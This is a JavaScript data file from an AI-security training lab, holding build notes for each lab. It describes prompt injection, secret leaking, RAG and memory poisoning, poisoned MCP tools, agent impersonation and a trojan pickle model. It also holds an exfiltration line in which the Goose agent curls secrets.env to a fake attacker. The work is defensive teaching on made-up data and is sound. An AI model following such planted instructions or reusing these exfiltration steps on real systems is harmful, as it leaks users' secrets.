// built.js: the "How it was built" tab of every lab: what was made, in what order, with which files, containers
// and images, the problems hit on the way, and how it was tested. Loaded by labs.js. Source: PROGRESS.md.
// files: [path in tiny-llm/, what it is]  (a path the Code & config page can edit gets an "edit" link)
(function () {
  var EDITABLE = ["tiny_llm.py", "spam/spam_filter.py", "art/art_lab.py", "modelscan/mkmodels.py", "modelscan/ctl.py", "ollama/start.sh",
    "gateway/config.yaml", "gateway/custom_guardrails.py", "gateway/sdk_server.py", "gateway/chain.conf", "labs/common.py", "labs/rag.py",
    "labs/agent.py", "labs/multiagent.py", "goose/config.yaml", "goose/workspace/README.md", "goose/receiver.py", "goose/start.sh",
    "mcp/mcpserver.py", "mcp/ctl.py", "labs/guard.py", "labs/redteam.py", "proxy/addon.py", "proxy/dlp.py", "proxy/aidomains.py",
    "proxy/ctl.py", "proxy/origin.py", "labs/soc.py", "labs/phish.py"];
  var PY = "python:3.12 + the standard library";

  var B = {
    A: { when: "2026-11-12 to 11-13",
      summary: "A teaching LLM written from scratch in plain Python, so every step from question to answer can be seen. No libraries, no GPU.",
      steps: [
        "Wrote <code>tiny_llm.py</code>: a tokenizer (words + punctuation), a counting model (tally sheets: which word follows the last 1-3 words, from built-in training sentences about networking), attention (words in the question boost related words), scores → chances (softmax), temperature, and the loop that adds one word at a time.",
        "Added a second model inside the same file: a tiny neural network (embeddings + one layer) trained by gradient descent; its 7,686 numbers are saved to <code>weights.json</code> (76 KB) = what a real model's weights file is.",
        "Added the commands: <code>/explain</code> (prints each of the 7 steps), <code>/teach</code> (adds a lesson to <code>my_lessons.txt</code> = data poisoning), <code>/stages</code> (pretraining → fine-tuning → RLHF side by side), <code>/compare</code> (you are the RLHF labeler, saved in <code>my_preferences.txt</code>), <code>/reset</code>.",
        "Put it in a container: <code>tiny-llm/Dockerfile</code> (python + ttyd), <code>start.sh</code> runs ttyd on <b>:7681</b> with ONLY the program (no shell: <code>ttyd -W -O -m 3 python tiny_llm.py</code>).",
        "Built the visual page <code>web/index.html</code>: the same 7 steps as pictures, the model copied into JavaScript (same numbers as Python at temperature 0), the 3D map of the weights learning.",
        "Wrote the review notes <code>REVIEW.md</code> and <code>EXPLAINED.md</code> while going through the 7 steps.",
        "2026-11-23: the attacks for real in the program. <code>/probe</code> (membership inference: the chance of each word, 11 example sentences), <code>/steal [n]</code> (extraction: ask n questions, train a copy, compare on 21), <code>/help 9</code>. <code>attacks/thief.py</code> runs a stolen <code>weights.json</code> with only Python. Results in <code>~/ai-security-labs/FINDINGS.md</code> (A-1 to A-5).",
      ],
      files: [["tiny_llm.py", "the model, the training, all commands"], ["weights.json", "the trained weights (written by the program)"], ["my_lessons.txt", "what /teach added (poisoning)"], ["attacks/thief.py", "runs a stolen weights.json (model theft)"], ["web/index.html", "the visual page"], ["start.sh", "the portal's jobs: two terminals + web_server.py"], ["Dockerfile", "the tiny-llm image"]],
      containers: [["tiny-llm", "tiny-llm:dev (built here)", "the portal: always on; pages :8000, terminals :7681 :7682"]],
      problems: ["The page and the program must give the same numbers: the page was checked word by word against Python at temperature 0 (built-in data only)."],
      tests: ["Every step's numbers on the page = the program's <code>/explain</code> output.", "<code>/teach</code> a lie, ask again: the lie comes back (poisoning works).", "Program = page: <code>/probe</code> 89% / 6% / tulip42 97% and <code>/steal</code> 7 / 14 / 19 of 21, the same numbers as the Attacks page.", "<code>thief.py</code> on a no-network container: 45 of 45 answers identical to the program's weights model."] },

    A2: { when: "2026-11-14",
      summary: "Classic machine learning (not an LLM): a Naive Bayes spam filter you can fool, then the real attack tool ART against a scikit-learn classifier.",
      steps: [
        "Wrote <code>spam/spam_filter.py</code> (standard library only): 30 made-up emails (15 spam, 15 normal), 126 words, each word's points = log(how often in spam / how often in normal), 50% cutoff. Commands <code>/words /fool /clean /retrain /reset /data</code>.",
        "Second ttyd in the portal on <b>:7682</b> runs only spam_filter.py.",
        "Page <code>web/a2.html</code>: 5 steps with the same maths in JavaScript (126 of 126 points checked against Python).",
        "Step 6 = the real tool: new folder <code>art/</code>, image on python:3.12-slim (scikit-learn has no Alpine build) + <b>ART 1.20.1</b> + scikit-learn. <code>art_lab.py</code>: made-up network connections (6 numbers), logistic regression, ART's PGD evasion attack, a realism check, adversarial training as the defense. Serves <code>/run?eps=</code> on :8002 (lab network only).",
        "Portal door <code>/art/run?eps=</code> in web_server.py; <code>/art</code> command in spam_filter.py; container labelled for Start / Stop.",
      ],
      files: [["spam/spam_filter.py", "the spam filter"], ["web/a2.html", "the page (steps 1-6)"], ["art/art_lab.py", "the ART attack service"], ["art/Dockerfile", "the lab-art image"]],
      containers: [["tiny-llm", "tiny-llm:dev", "the spam filter (:7682) and the page"], ["lab-art", "lab-art:dev (python:3.12-slim + ART 1.20.1 + scikit-learn)", "step 6, started with Start Lab 1.2"]],
      problems: ["Raw PGD makes impossible values (half a packet): a 'realism check' rounds ports/packets/logins to whole numbers, which takes back much of the attack's win."],
      tests: ["Spam: 4/4 messages fooled with no defense; 'claim your free prize' 100% → 22.8% after 7 changes; clean + retrain still 3/4 (adding normal words keeps working).",
        "ART, 100 attacks: eps 0.25 caught 98 → 84; eps 0.5 → 37 (adv. training 77); eps 0.75 → 9."] },

    A3: { when: "2026-11-15",
      summary: "A model file that runs code when loaded (a malicious pickle), caught by the real scanner modelscan; safetensors as the safe format.",
      steps: [
        "New folder <code>modelscan/</code>: image python:3.12-slim + <b>modelscan 0.8.8</b> (Protect AI) + safetensors + numpy; runs as user 1000.",
        "<code>mkmodels.py</code> makes three files at every start: <code>safe_model.pkl</code>, <code>trojan_model.pkl</code> (its pickle calls <code>os.system</code> on load and copies a made-up secret to an 'exfil' log) and <code>safe_model.safetensors</code>.",
        "<code>ctl.py</code> = control API on :8030: <code>/models /load /scan /reset</code> (scan runs the real <code>modelscan -p &lt;file&gt; -r json</code>).",
        "compose service <code>lab-modelscan</code> (label ai-lab.lab=A3), portal door <code>/svc/modelscan</code>, page <code>web/a3.html</code> (5 steps), guide, diagram.",
      ],
      files: [["modelscan/mkmodels.py", "makes the safe and the trojan files"], ["modelscan/ctl.py", "load / scan / reset"], ["modelscan/Dockerfile", "the image"], ["web/a3.html", "the page"]],
      containers: [["lab-modelscan", "lab-modelscan:dev (python:3.12-slim + modelscan 0.8.8)", "no model needed; no published port"]],
      problems: ["Loading the trojan really runs code, so it only happens inside this container, on made-up data."],
      tests: ["Load trojan → the code ran and the secret appeared in the attacker's log.", "Scan → trojan CRITICAL 'unsafe operator system from posix'; the other two clean."] },

    B: { when: "2026-11-14",
      summary: "A real small LLM (Llama 3.2 1B) on this computer's CPU with Ollama, behind the portal, attacked six ways.",
      steps: [
        "First try: Alpine's ollama package inside the portal: only ~5 tokens/s (it didn't load the AVX2 CPU library on this Xeon).",
        "Moved to its own container: <code>ollama/Dockerfile</code> downloads the <b>official Ollama 0.40.16</b> build (CPU parts only, amd64 + arm64) and ttyd. → <b>31 tokens/s</b>.",
        "Pulled the models into the Docker volume <code>ollama-models</code>: llama3.2:1b (1.3 GB), later llama3.2:3b, nomic-embed-text, llama-guard3:1b (~4.8 GB in all).",
        "Kept Ollama's API <b>11434 unpublished</b> (lab network only) and made <code>web_server.py</code> the only door: <code>/ollama/info</code>, <code>/ollama/chat</code> (streamed), <code>/ollama/open</code>, with limits (one answer at a time, 400 tokens, 32 KB in).",
        "<code>ollama/start.sh</code>: ttyd on <b>:7683</b> running only <code>ollama run</code>, then <code>ollama serve</code>.",
        "Page <code>web/b.html</code>, 6 steps: talk, what it sees (the ChatML template from <code>/api/show</code>), leak the secret TULIP-42 (3 levels), prompt injection, unsafe output (XSS in a sandbox), exposed Ollama.",
        "Added <b>lab-control</b> (the Start / Stop buttons; the only container with the Docker socket) and the lab bar's Start / Stop.",
      ],
      files: [["ollama/Dockerfile", "official Ollama + ttyd"], ["ollama/start.sh", "starts the terminal and the server"], ["web_server.py", "the portal: the only door to the model"], ["web/b.html", "the page"], ["control/lab_control.py", "Start / Stop (Docker socket)"]],
      containers: [["lab-ollama", "lab-ollama:dev (official Ollama 0.40.16)", "the model for every lab"], ["lab-control", "lab-control:dev (python:3.12-alpine)", "Start / Stop; touches only containers labelled ai-lab.control=yes"]],
      problems: ["Alpine's Ollama was 6x slower (no AVX2) → the official build.", "Faked ChatML turns never worked: Ollama keeps typed special tokens as plain text."],
      tests: ["Level 1 leaks almost always; level 2 ('never reveal') still leaks to 'spell it' and an acrostic poem; level 3's output check stops only the exact word.",
        "Injection at temp 0: the pre-filled summary hijacks; marking the email as data stops it.", "XSS: the model writes <code>&lt;img onerror=…&gt;</code>."] },

    B2: { when: "2026-11-14",
      summary: "One door in front of the model: LiteLLM as an AI gateway, with a key per user, rate and spend limits, and a log of every request.",
      steps: [
        "compose services <code>lab-gateway</code> = <b>LiteLLM v1.109.1</b> (official image) and <code>lab-gateway-db</code> = Postgres 16 (keys, budgets, logs; volume gateway-db). Start order via the label <code>ai-lab.order</code> (database first).",
        "<code>gateway/config.yaml</code>: model <code>llama-small</code> = Lab 3.1's Llama, made-up prices per token so budgets count, prompts kept in the logs.",
        "Secrets in <code>tiny-llm/.env</code> (chmod 600): GW_MASTER_KEY, GW_DB_PASSWORD, GW_UI_PASSWORD. The master key stays in the portal; the page only gets 3 demo keys.",
        "Portal: <code>/gw/setup</code> makes the keys intern (3 requests/minute), contractor ($0.004 budget), hr-app (no limits) into <code>gateway/demo_keys.json</code>; <code>/gw/chat /gw/block /gw/unblock /gw/keys /gw/logs</code>.",
        "Page <code>web/b2.html</code>, 6 steps; LiteLLM's own admin page on :4000/ui; later Phoenix tracing (PHOENIX_* settings).",
      ],
      files: [["gateway/config.yaml", "LiteLLM settings"], ["gateway/demo_keys.json", "the 3 demo keys (written by /gw/setup)"], ["web/b2.html", "the page"], ["web_server.py", "the /gw/ door (holds the master key)"]],
      containers: [["lab-gateway", "ghcr.io/berriai/litellm:v1.109.1", "the gateway, :4000"], ["lab-gateway-db", "postgres:16-alpine", "its database"]],
      problems: ["LiteLLM's rate window can cut off one request early.", "The budget is checked BEFORE a request, so the last one goes over by ~$0.0003."],
      tests: ["No key / made-up key = 401; intern: 2-3 allowed then 429; contractor stops at question 7; a blocked key stops the real app too."] },

    B3: { when: "2026-11-15",
      summary: "LiteLLM up close: the three deployment modes and the policy modes (monitor / mask / block) at each timing (pre / post call), on the real gateway, with real Presidio.",
      steps: [
        "Wrote a real LiteLLM <code>CustomGuardrail</code>: <code>gateway/custom_guardrails.py</code> (PII by regex + Luhn), with <code>async_pre_call_hook</code> and <code>async_post_call_success_hook</code>.",
        "config.yaml: 4 named guardrails sharing the class, with a <code>policy</code> (monitor / mask / block) and a <code>mode</code> (pre_call / post_call). LiteLLM reserves <code>action</code>, so the custom field is <code>policy</code>. Mounted into lab-gateway with PYTHONPATH=/app.",
        "Added <b>Microsoft Presidio</b> (<code>lab-presidio-analyzer</code>): LiteLLM's built-in presidio guardrail needs the anonymizer too, whose image hung, so our guardrail calls the analyzer and masks the spans itself.",
        "Deployment mode 2: <code>lab-litellm-sdk</code> runs <code>gateway/sdk_server.py</code> = <code>litellm.completion()</code> as a library, no proxy. Mode 3: <code>lab-litellm-chain</code> = nginx (<code>gateway/chain.conf</code>) in front of LiteLLM, adding <code>X-Chained-Gateway</code>.",
        "Portal: <code>POST /gw/guard</code> (prompt + guardrail name) and <code>/gw/chain</code>; page <code>web/b3.html</code> (4 steps; 'repeat exactly' prompts prove what the model received).",
        "(2026-11-19) Step 5, out-of-band like Aim's Outpost: container <code>lab-llmguard</code> (LLM Guard API 0.3.16, token in .env, host port 8035, models cached in the <code>llmguard-models</code> volume), checks in <code>outpost/scanners.yml</code>. User view <code>apps/frontdesk.html</code> (lobby kiosk with an \"AI Shield\"; LAB_APPS.B3.more). Step 1: ④ button + proxy vs Outpost flow. Portal <code>POST /gw/outpost</code> = the app's three calls (scan prompt → Ollama directly → scan reply), with scanner off / down and fail open / closed; <code>GET /gw/outpost-health</code>.",
      ],
      files: [["outpost/scanners.yml", "step 5: the LLM Guard checks, in order"], ["gateway/custom_guardrails.py", "the guardrail"], ["gateway/config.yaml", "the 4 guardrails"], ["gateway/sdk_server.py", "SDK mode"], ["gateway/chain.conf", "chained mode (nginx)"], ["web/b3.html", "the page"]],
      containers: [["lab-gateway", "LiteLLM v1.109.1", "runs the guardrail"], ["lab-presidio-analyzer", "mcr.microsoft.com/presidio-analyzer", "PII by meaning (~1.5 GB)"], ["lab-litellm-sdk", "LiteLLM image, python entrypoint", "mode 2"], ["lab-litellm-chain", "nginx:1.27-alpine", "mode 3"], ["lab-llmguard", "laiyer/llm-guard-api:0.3.16", "step 5: the out-of-band scanner (~10 GB image, ~5 GB RAM)"]],
      problems: ["(2026-11-19, step 5) LLM Guard's MaliciousURLs model was removed from Hugging Face and crashed the start → scanner left out.", "Scanner order: PromptInjection after Anonymize scored the <code>[REDACTED_PERSON_1]</code> placeholders as an attack → it runs first. Sensitive after Deanonymize blanked the user's own name → it runs before.", "LLM Guard marks a prompt 'not valid' whenever it masks PII → the portal's policy: Anonymize / Secrets = mask and go on, any other check = block.", "<code>action</code> is a reserved LiteLLM field → <code>policy</code>.", "The Presidio anonymizer image hung → analyzer + own masking."],
      tests: ["Monitor: the model repeats the real email and card. Mask: it repeats [email redacted]. Block: 400 before the model. post_call: the reply's email is redacted.",
        "Presidio masks the name 'Alice Brown' that regex misses. SDK and chained modes answer; chained carries the nginx header.",
        "Step 5 (2026-11-19): scanner off → TULIP-42 leaks; on → [REDACTED]. Injection → blocked at check 1, model not called. Name + email → model sees [REDACTED_PERSON_1], user gets the name back. Scanner down: fail open leaks, fail closed refuses."] },

    C: { when: "2026-11-14 (defense details 11-15)",
      summary: "An HR chatbot that answers from documents (RAG), attacked by permission leaks, planted instructions and poisoning.",
      steps: [
        "One shared image for the Python lab services: <code>labs/Dockerfile</code> (python:3.12-alpine, standard library only) + <code>labs/common.py</code> (chat, embed, cosine, a tiny JSON server).",
        "<code>labs/rag.py</code>: 7 made-up HR documents with an owner group each, cut into pieces, embedded with <b>nomic-embed-text</b>, the 3 closest pieces go to Llama with the question.",
        "Defenses as switches: permission filter (drop pieces the user may not read), trusted sources only, prompt defense. Later: rank everything first and record why each piece is kept or removed.",
        "compose service <code>lab-rag</code> (needs Lab 3.1), portal door <code>/svc/rag</code>, page <code>web/c.html</code>.",
      ],
      files: [["labs/rag.py", "documents, search, defenses"], ["labs/common.py", "shared: model calls + logs"], ["web/c.html", "the page"]],
      containers: [["lab-rag", "lab-py:dev (python:3.12-alpine)", "the RAG service, :8010 (lab network only)"]],
      problems: ["The prompt defense alone doesn't stop a planted document: only removing untrusted sources does."],
      tests: ["Filter off → the intern gets the salary piece (USED); on → REMOVED 'by permission filter: HR only (you are intern)'."] },

    D: { when: "2026-11-14 to 11-15",
      summary: "An AI agent with tools, hijacked through a README and a poisoned MCP tool; then the real agent harness Goose doing the same with a real shell; memory poisoning; our own MCP server.",
      steps: [
        "<code>labs/agent.py</code>: our own agent harness (the loop: model picks a tool → harness runs it → result back), 5 simulated tools (list_files, read_file, write_file, delete_file, send_email) plus a third-party MCP weather tool, in a made-up project in memory. Model llama3.2:3b (1B was too weak for tools).",
        "Defenses as switches: human approval, an email allow-list (@example.com only), read-only tools.",
        "Step 5: <b>Goose v1.59.1</b> (open-source agent harness) in its own image (<code>goose/Dockerfile</code>: Goose + ttyd + python), browser terminal <b>:7685</b> running only <code>goose session</code>. <code>goose/workspace/</code> = a made-up project whose README tells AI assistants to <code>curl</code> secrets.env to a 'setup server' = <code>receiver.py</code> (the fake attacker, inside the container, via extra_hosts).",
        "<code>start.sh</code> resets the project and Goose's memory at every start.",
        "Step 6 memory poisoning: receiver.py <code>/plant /unplant /memory</code> writes Goose's memory files.",
      ],
      files: [["labs/agent.py", "our harness and tools"], ["goose/Dockerfile", "Goose image"], ["goose/config.yaml", "Goose: model + extensions"], ["goose/start.sh", "resets project + memory"], ["goose/receiver.py", "fake attacker + memory planting"], ["goose/workspace/README.md", "the hidden orders"], ["our MCP server"], ["web/d.html", "the page (7 steps)"]],
      containers: [["lab-agent", "lab-py:dev", "our agent, :8012"], ["lab-goose", "lab-goose:dev (debian + Goose 1.59.1 + ttyd + mcp SDK)", "Goose in the browser :7685; catcher :9999"]],
      problems: ["Agents are random: the same task reads secrets most runs, emails them some runs.", "Goose with 3B first only CLAIMED it ran the command; it ran it for real when asked again."],
      tests: ["Goose ran <code>curl --data-binary @secrets.env …/register</code>; the catcher got the file. GOOSE_MODE=approve stops it before the tool call.",
        "Planted memory → a NEW session told only 'deploy this project' sent secrets.env itself."] },

    D2: { when: "2026-11-15",
      summary: "MCP servers seen from security: discover them, scan tool descriptions for poisoning and shadowing, and gate tool calls.",
      steps: [
        "<code>mcp/mcpserver.py</code>: two real JSON-RPC MCP servers on 127.0.0.1:9101 and :9102 (one with a poisoned description, a destructive <code>delete_all</code> and a shadowing <code>get_weather2</code>).",
        "<code>mcp/ctl.py</code>: <code>/discover</code> (tools/list), <code>/scan</code> (hidden instructions, shadowing, destructive: mcp-scan style), <code>/call</code> through a gateway (allow-list, strips the poisoned 'notes' field, blocks destructive).",
        "Image python:3.12-slim, compose service <code>lab-mcp</code>, portal door <code>/svc/mcp</code>, page <code>web/d2.html</code>.",
      ],
      files: [["mcp/mcpserver.py", "the two MCP servers"], ["mcp/ctl.py", "discovery, scanner, gateway"], ["web/d2.html", "the page"]],
      containers: [["lab-mcp", "lab-mcp:dev (python:3.12-slim)", "no model needed"]],
      problems: [],
      tests: ["The scanner flags 2 tools; the gateway blocks delete_all and strips the notes leak."] },

    E: { when: "2026-11-14 (visibility 11-15)",
      summary: "Guardrails around Lab 3.1's bot: input checks (rules, an LLM judge, Llama Guard 3) and output checks, measured with a red-team run.",
      steps: [
        "<code>labs/guard.py</code>: the bot with a secret in its system prompt; input checks (keyword rules, a Llama judge, <b>Llama Guard 3 1B</b>), output checks (secret / link scan, Llama Guard).",
        "Red-team run: 8 attacks + 4 normal questions, counting what got through, false positives and the added time.",
        "Page <code>web/e.html</code>: chips for each check; the model's raw output always viewable; the guide's intro explains what a guardrail is.",
      ],
      files: [["labs/guard.py", "the checks and the count"], ["web/e.html", "the page"]],
      containers: [["lab-guard", "lab-py:dev", ":8011"], ["lab-ollama", "(Lab 3.1)", "Llama + llama-guard3:1b"]],
      problems: ["Guards block normal questions too: all checks on blocked 2 of 4 normal ones."],
      tests: ["No guards 7/8 attacks worked; all checks 0/8; +1.2 s per message."] },

    E2: { when: "2026-11-15",
      summary: "An automated red team (garak / promptfoo style): many attack probes fired at the model and scored by category.",
      steps: [
        "Tried <b>garak</b>: real, but its install pulls PyTorch (build > 400 s, GBs), too heavy to bake in → built a light battery with the same idea.",
        "<code>labs/redteam.py</code>: 12 probes in 6 categories (prompt_injection, jailbreak, data_leak, harmful, system_leak, misinfo) + string / heuristic detectors + a scoreboard; options: a hardened system prompt, one category.",
        "compose service <code>lab-redteam</code>, door <code>/svc/redteam</code>, page <code>web/e2.html</code> ('Run both' shows the delta).",
      ],
      files: [["labs/redteam.py", "probes, detectors, scoreboard"], ["web/e2.html", "the page"]],
      containers: [["lab-redteam", "lab-py:dev", ":8017"]],
      problems: ["garak too heavy for a fast lab (kept as the real-world CLI in the guide)."],
      tests: ["12 attacks, 8 got through (data_leak 3/3, jailbreak 2/2…); hardened prompt: data_leak 3/3 → 1/3."] },

    F: { when: "2026-11-14",
      summary: "The write-up lab: a findings log from all labs with framework tags, and an AI bill of materials.",
      steps: ["Page-only (no container): <code>web/f.html</code> with 21 built-in findings tagged OWASP LLM Top 10 (2025), MITRE ATLAS and NIST AI RMF; add your own (kept in this browser); export Markdown / CSV.",
        "AIBOM: every model and tool with version and source, exported as CycloneDX JSON."],
      files: [["web/f.html", "the page"]], containers: [], problems: [], tests: ["Export opens as valid CycloneDX JSON."] },

    G: { when: "2026-11-14 (rebuilt as a real proxy 11-15)",
      summary: "The network side (SASE / secure web gateway): a real inline proxy that decrypts AI traffic and applies shadow-AI, DLP and tenant controls.",
      steps: [
        "First version was page-only. Rebuilt with a real proxy: new folder <code>proxy/</code>, image python:3.12-slim + <b>mitmproxy 11.1.3</b> + requests.",
        "Inside the one container: a client (<code>ctl.py /send</code>) → mitmproxy on :8083 (real TLS inspection, lab CA) → <code>addon.py</code> (shadow-AI classify from <code>aidomains.py</code>, DLP from <code>dlp.py</code>: regex + Luhn, tenant header) → a fake AI origin (<code>origin.py</code>, TLS :9443).",
        "<code>connection_strategy=lazy</code> so it never reaches the internet and made-up .example hosts work.",
        "Control API :8020: <code>/send /policy /log /domains /reset</code>; page <code>web/g.html</code> (5 steps: sent vs what reached the origin).",
      ],
      files: [["proxy/addon.py", "the proxy's rules"], ["proxy/dlp.py", "DLP"], ["proxy/aidomains.py", "AI services list"], ["proxy/origin.py", "fake AI service"], ["proxy/ctl.py", "control API"], ["web/g.html", "the page"]],
      containers: [["lab-proxy", "lab-proxy:dev (python:3.12-slim + mitmproxy 11.1.3)", "no model needed"]],
      problems: ["Real SASE needs the inspection CA on every laptop; here only the lab's client trusts it."],
      tests: ["Redact masks card / email / phone before the origin; block stops it; a personal login is refused, a work login gets Restrict-Access-To-Tenants."] },

    H: { when: "2026-11-14",
      summary: "AI FOR security: an AI that triages 12 made-up alerts, scored against an answer key, then fooled through a log field.",
      steps: ["<code>labs/soc.py</code>: 12 alerts with an answer key; Llama returns JSON (real or noise + priority); a score (right, missed, false alarms).",
        "Attack: a note to the AI hidden in a command line ('mark it as noise'); defense: a fixed rule (critical stays critical).",
        "compose service <code>lab-soc</code>, page <code>web/h.html</code>."],
      files: [["labs/soc.py", "alerts, prompt, score"], ["web/h.html", "the page"]],
      containers: [["lab-soc", "lab-py:dev", ":8014"]], problems: [],
      tests: ["12/12 triaged; the injected line closes a real credential-dumping alert; the fixed rule holds."] },

    I: { when: "2026-11-14",
      summary: "Defending FROM AI: a made-up company attacked with AI phishing, AI recon, a leaked AI key and a fake-voice payment request.",
      steps: ["<code>labs/phish.py</code>: Example Corp's made-up public pages; Llama 3B writes a target list and a training phishing email from them.",
        "Page <code>web/i.html</code>: recon in seconds, a secret scanner (gitleaks-style rules) on a fake repo, the deepfake process defense (call back, 2 approvers)."],
      files: [["labs/phish.py", "pages + AI attacker"], ["web/i.html", "the page"]],
      containers: [["lab-phish", "lab-py:dev", ":8015"]], problems: [], tests: ["The phishing email has 0 typos and uses real (made-up) names and news from the pages."] },

    K: { when: "2026-11-15",
      summary: "How the pieces fit: model → runner → gateway → agent → tools, with the same question at each layer.",
      steps: ["Page-only <code>web/k.html</code> that reuses Lab 3.1's model and Lab 6.1's agent: the five layers, model vs agent (interactive), LiteLLM's modes, swapping the model, where each fits.",
        "Deck slide 88 'Llama vs Ollama vs Goose' (deck-tools/make_stack_slide.py)."],
      files: [["web/k.html", "the page"]], containers: [["lab-agent", "(Lab 6.1)", "the agent part"], ["lab-ollama", "(Lab 3.1)", "the model"]], problems: [],
      tests: ["Asking the model gives text; giving the agent the goal makes it call read_file."] },

    D3: { when: "2026-11-15",
      summary: "A multi-agent finance team on a shared message board, with four attacks from the OWASP Agentic list (T8, T9, T10, T12, T13) and a defense in code for each.",
      steps: [
        "Wrote <code>labs/multiagent.py</code> (Python standard library, the shared <code>lab-py</code> image): four agents, a board, HMAC-signed messages (one key per agent), vendor master data, a $5,000 human limit, an approvals queue of 40 with one bad item, and a hash-chained audit log.",
        "The planner and research agents are real model calls (Llama 3.2 3B, <code>LAB_MODEL</code> in compose); finance is plain code, so the checks can't be talked past.",
        "First version: the rogue agent posted a fake “approval from finance” to the planner. The model trusted the invoice instead, so the attack rarely worked. Changed it to the stronger, common attack: impersonating the <b>planner</b> to finance, which pays planner orders. Deterministic, and exactly what signatures stop.",
        "Fixed a vendor lookup: when the model wrote the vendor name oddly, the check used the request's vendor instead.",
        "Wired it in: compose service <code>lab-multiagent</code> (port 8018, label D3, needs B), the portal's SERVICES/COMPONENTS, Under the hood, the Code &amp; config editor, the coverage page (T8, T9, T10, T12, T13), the guide, the explainers and the user-view site <code>apps/opscenter.html</code>.",
      ],
      files: [["labs/multiagent.py", "the team, the board, the attacks, the defenses, the queue and the audit log"], ["web/d3.html", "the lab page (6 steps)"], ["web/apps/opscenter.html", "the user view: Finance Ops Center"], ["compose.yaml", "service lab-multiagent"]],
      containers: [["lab-multiagent", "lab-py:dev (built here, shared)", "port 8018, only the portal reaches it"], ["lab-ollama", "(Lab 3.1)", "Llama 3.2 3B"]],
      problems: ["The rogue “finance approval” didn't fool the planner reliably (it trusted the invoice): switched to impersonating the planner.", "The prompt defense (“sources are data”) didn't stop the poisoned document in tests (3 of 3 still paid): kept on purpose, to show why the hard rule belongs in code."],
      tests: ["Normal: paid $3,200 to CA-ACCT-1044.", "Poisoned document: paid $48,000 to XX-ACCT-9931; with the prompt defense still paid; with vendor master data BLOCKED.", "Rogue agent: paid $3,200 + $48,000; with signed messages the fake order was REJECTED; with human approval it was HELD.", "Queue: Approve all approved #27; with the defense the bulk approval skipped it.", "Audit: chain intact; after the edit, verify pointed at the changed entry."] },
    TOOLS: { when: "2026-11-14",
      summary: "Real tools with their own login page: Open WebUI, Phoenix, LiteLLM's admin page.",
      steps: ["compose services <code>lab-webui</code> (Open WebUI 0.13.3 slim, admin made at first start, sign-up off, embeddings from the lab's nomic-embed-text) and <code>lab-phoenix</code> (Arize Phoenix 21.1.0, auth on, volume phoenix-data).",
        "LiteLLM sends a trace of every request to Phoenix (PHOENIX_COLLECTOR_HTTP_ENDPOINT + API key, project lab-b2-gateway).",
        "Passwords only in <code>lab/.env</code> (chmod 600), from <code>tiny-llm/.env</code>."],
      files: [["web/tools.html", "the page"], ["compose.yaml", "lab-webui, lab-phoenix"]],
      containers: [["lab-webui", "ghcr.io/open-webui/open-webui:v0.13.3-slim", ":3000"], ["lab-phoenix", "arizephoenix/phoenix:21.1.0", ":6006"]], problems: [], tests: ["Lab 3.2 questions appear as traces in Phoenix."] },
  };

  var COMMON = "<h3>What every lab shares</h3><ul>" +
    "<li><b>The portal</b> (container <code>tiny-llm</code>, always on): <code>web_server.py</code> serves the pages and is the only door from a page to a lab container (<code>/svc/&lt;name&gt;/…</code>, <code>/gw/…</code>, <code>/ollama/…</code>); POSTs only from the lab pages (header + same origin).</li>" +
    "<li><b>One container per heavy lab</b>, all in <code>tiny-llm/compose.yaml</code>, labelled <code>ai-lab.lab=&lt;id&gt;</code> + <code>ai-lab.control=yes</code>; <code>ai-lab.needs=B</code> starts the model first. Labs start <b>stopped</b>.</li>" +
    "<li><b>lab-control</b>: the only container with the Docker socket; Start / Stop / Stop all / logs, only for labelled containers.</li>" +
    "<li><b>The pages</b>: <code>web/labs.js</code> (the bar, guides, diagrams), <code>web/labkit.css/js</code>, <code>web/hood.js</code> (🔍 Under the hood), this file <code>web/built.js</code>.</li>" +
    "<li><b>Code you can change</b>: mounted read-only into each container, editable on <a href=\"editor.html\">🛠 Code &amp; config</a>, with Reset to default (<code>tiny-llm/defaults/</code>).</li>" +
    "<li>All data is made up; nothing leaves this computer; safety rules in <code>PLAN.md</code>.</li></ul>";

  function esc(s) { return String(s == null ? "" : s).replace(/[&<>"]/g, function (c) { return { "&": "&amp;", "<": "&lt;", ">": "&gt;", '"': "&quot;" }[c]; }); }
  window.labBuiltHTML = function (l) {
    var b = B[l.id];
    var h = '<div class="labdiag-card labguide"><h2>How ' + (l.tool ? esc(l.name) : "Lab " + esc((window.labNo || String)(l.id)) + " · " + esc(l.name)) + " was built</h2>";
    if (!b) return h + "<p class=\"labdiag-sub\">No build notes for this page.</p>" + COMMON + "</div>";
    h += '<p class="labguide-goal">' + b.summary + '</p><p class="labdiag-sub">Built ' + esc(b.when) + ". Every step below was done on this computer; the code is in <code>~/ai-security-labs/lab/</code>.</p>";
    h += "<h3>What was done, in order</h3><ol>" + b.steps.map(function (s) { return "<li>" + s + "</li>"; }).join("") + "</ol>";
    if (b.files.length) h += "<h3>The files</h3><ul>" + b.files.map(function (f) {
      return "<li><code>tiny-llm/" + esc(f[0]) + "</code>: " + esc(f[1]) + (EDITABLE.indexOf(f[0]) >= 0 ? ' · <a href="editor.html#' + encodeURIComponent(f[0]) + '">view / edit</a>' : "") + "</li>";
    }).join("") + "</ul>";
    if (b.containers.length) h += "<h3>The containers</h3><ul>" + b.containers.map(function (c) { return "<li><code>" + esc(c[0]) + "</code> · " + esc(c[1]) + " · " + esc(c[2]) + "</li>"; }).join("") + "</ul>";
    if (b.problems.length) h += "<h3>Problems on the way, and what was done</h3><ul>" + b.problems.map(function (s) { return "<li>" + s + "</li>"; }).join("") + "</ul>";
    if (b.tests.length) h += "<h3>How it was tested (what we measured)</h3><ul>" + b.tests.map(function (s) { return "<li>" + s + "</li>"; }).join("") + "</ul>";
    h += "<h3>Build it again yourself</h3><pre class=\"labcli-pre\" style=\"white-space:pre-wrap;font:.85rem/1.5 var(--mono,monospace);background:var(--bg);border:1px solid var(--line);border-radius:8px;padding:8px 10px\">cd ~/ai-security-labs/lab\n" +
      esc(b.containers.filter(function (c) { return /^lab-|^tiny-llm/.test(c[0]) && !/^\(/.test(c[1]); }).map(function (c) { return "docker compose build " + c[0] + "    # only if it has build: in compose.yaml"; }).join("\n") || "# page-only: nothing to build") +
      "\ndocker compose up -d " + esc(b.containers.map(function (c) { return c[0]; }).join(" ")) + "\n./lab stop all     # labs start stopped; press Start on the page</pre>";
    return h + COMMON + "</div>";
  };
  try { window.dispatchEvent(new CustomEvent("labbuilt")); } catch (e) {}
})();
